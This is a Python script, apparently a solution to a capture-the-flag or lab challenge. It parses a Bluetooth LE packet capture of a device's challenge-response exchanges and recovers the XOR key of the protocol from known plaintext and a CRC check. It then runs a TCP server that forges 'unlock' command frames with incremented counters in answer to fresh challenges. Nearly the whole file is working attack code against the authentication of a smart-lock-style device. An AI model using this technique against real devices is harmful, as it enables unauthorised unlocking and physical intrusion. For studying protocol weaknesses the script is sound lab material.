import argparse, os, re, socket, struct, threading, zlib
from collections import Counter
from scapy.all import rdpcap
from scapy.layers.bluetooth import L2CAP_Hdr, ATT_Hdr

PCAP="capture-5.pcap"; PORT=9101; BASE=5000
CFILE=os.path.join(os.path.dirname(os.path.abspath(__file__)),"last_counter.txt")
OP_RDRESP=0x0b; OP_WREQ=0x12; OP_WCMD=0x52; OP_NOT=0x1b; OP_IND=0x1d

def xor(a,b): return bytes(x^y for x,y in zip(a,b))
def crc32(d): return zlib.crc32(d)&0xffffffff
def load_ctr(d):
    try:
        with open(CFILE) as f: return max(d,int(f.read().strip()))
    except Exception: return d
def save_ctr(v):
    try:
        with open(CFILE,"w") as f: f.write(str(v))
    except Exception: pass

def read_pcap(path):
    rows=[]
    for pkt in rdpcap(path):
        ab=None
        if pkt.haslayer(L2CAP_Hdr):
            l2=pkt[L2CAP_Hdr]; pl=bytes(l2.payload)
            try: ab=pl[:int(l2.len)]
            except Exception: ab=pl
        elif pkt.haslayer(ATT_Hdr):
            ab=bytes(pkt[ATT_Hdr])
        if not ab: continue
        op=ab[0]; body=ab[1:]
        if op in (OP_NOT,OP_IND,OP_WREQ,OP_WCMD):
            if len(body)<2: continue
            rows.append((op,int.from_bytes(body[0:2],"little"),body[2:]))
        else:
            rows.append((op,0,body))
    return rows

def load(path):
    rows=read_pcap(path); sess=[]; cur=None; hc=hcmd=hs=None; last=None
    for op,h,v in rows:
        if op==OP_RDRESP and 1<=len(v)<=2:
            last=v
        elif op in (OP_NOT,OP_IND) and len(v)==4:
            hc=h; cur={"ch":v,"cmd":None,"st":None,"rd":last}; sess.append(cur); last=None
        elif op in (OP_WREQ,OP_WCMD) and len(v)==11:
            hcmd=h
            if cur: cur["cmd"]=v
        elif op in (OP_NOT,OP_IND) and len(v)==11:
            hs=h
            if cur: cur["st"]=v
    sess=[s for s in sess if s["cmd"]]
    return sess,{"ch":hc,"cmd":hcmd,"st":hs}

def recover(sess):
    stb=[s["st"][0] for s in sess if s["st"]]
    key0=Counter(stb).most_common(1)[0][0] if stb else 0
    anchors=[s for s in sess if s["rd"] is not None]
    for endian in ("little","big"):
        for s0 in anchors:
            base=int.from_bytes(s0["rd"],endian)
            for delta in (0,1,-1,2,-2):
                C=(base+delta)&0xffff; cb=struct.pack("<H",C)
                op=s0["cmd"][0]^key0
                k711=xor(s0["cmd"][7:11],struct.pack("<I",crc32(bytes([op])+cb+s0["ch"])))
                key=bytes([key0])+xor(s0["cmd"][1:3],cb)+xor(s0["cmd"][3:7],s0["ch"])+k711
                ok=True
                for s in sess:
                    pt=xor(s["cmd"],key)
                    if pt[3:7]!=s["ch"]: ok=False;break
                    if struct.unpack("<I",pt[7:11])[0]!=crc32(pt[0:7]): ok=False;break
                    if s["rd"] is not None and struct.unpack("<H",pt[1:3])[0]!=(int.from_bytes(s["rd"],endian)+delta)&0xffff: ok=False;break
                if ok:
                    cnts=[struct.unpack("<H",xor(s["cmd"],key)[1:3])[0] for s in sess]
                    return key,key0,max(cnts),sorted(set(cnts))
    raise SystemExit("Chiave non trovata (con ancora read)")

def frame(cop,c,ch,key):
    p7=bytes([cop])+struct.pack("<H",c&0xffff)+ch
    return xor(p7+struct.pack("<I",crc32(p7)),key)

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--pcap",default=PCAP); ap.add_argument("--analyze",action="store_true")
    a=ap.parse_args()
    sess,H=load(a.pcap)
    key,key0,maxc,cnts=recover(sess)
    cop=0x4d^key0   # 0x4d = byte "unlock" sul filo
    print("Sessioni:",len(sess),"| handle ch=0x%04x cmd=0x%04x st=0x%04x"%(H["ch"] or 0,H["cmd"] or 0,H["st"] or 0))
    print("CHIAVE:",key.hex(),"| key0:0x%02x | cop(unlock):0x%02x | counter pcap:"%(key0,cop),cnts)
    if a.analyze: return
    start=max(maxc,BASE,load_ctr(maxc)); ctr=[start]; lk=threading.Lock()
    def rl(conn):
        buf=b""
        while b"\n" not in buf:
            d=conn.recv(1024)
            if not d: break
            buf+=d
        return buf.decode(errors="replace").strip()
    def handle(conn,addr):
        try:
            line=rl(conn)
            if not line: return
            print("<",addr,line)
            m=re.match(r"NOTIFY\s+0x([0-9a-fA-F]+)\s+([0-9a-fA-F]+)",line)
            if not m: return
            ch=bytes.fromhex(m.group(2))
            with lk:
                ctr[0]+=1; c=ctr[0]; save_ctr(c)
            fr=frame(cop,c,ch,key)
            out="WRITE 0x%04x %s\n"%(H["cmd"],fr.hex())
            conn.sendall(out.encode()); print(">",addr,out.strip(),"counter=",c)
            r=rl(conn)
            if r:
                print("<",addr,r)
                m2=re.match(r"NOTIFY\s+0x([0-9a-fA-F]+)\s+([0-9a-fA-F]+)",r)
                if m2:
                    stt=xor(bytes.fromhex(m2.group(2)),key)
                    print("  status op=0x%02x %s"%(stt[0],"OK" if stt[0]==0 else "FAIL"))
        finally:
            conn.close()
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
    s.bind(("0.0.0.0",PORT)); s.listen(5)
    print("In ascolto su 0.0.0.0:%d (cop=0x%02x, cmd handle=0x%04x, primo counter=%d)"%(PORT,cop,H["cmd"],start+1))
    print("Connettiti alla VPN e clicca Run test. Ctrl+C per uscire.")
    try:
        while True:
            conn,addr=s.accept(); handle(conn,addr)
    except KeyboardInterrupt:
        pass

if __name__=="__main__":
    main()
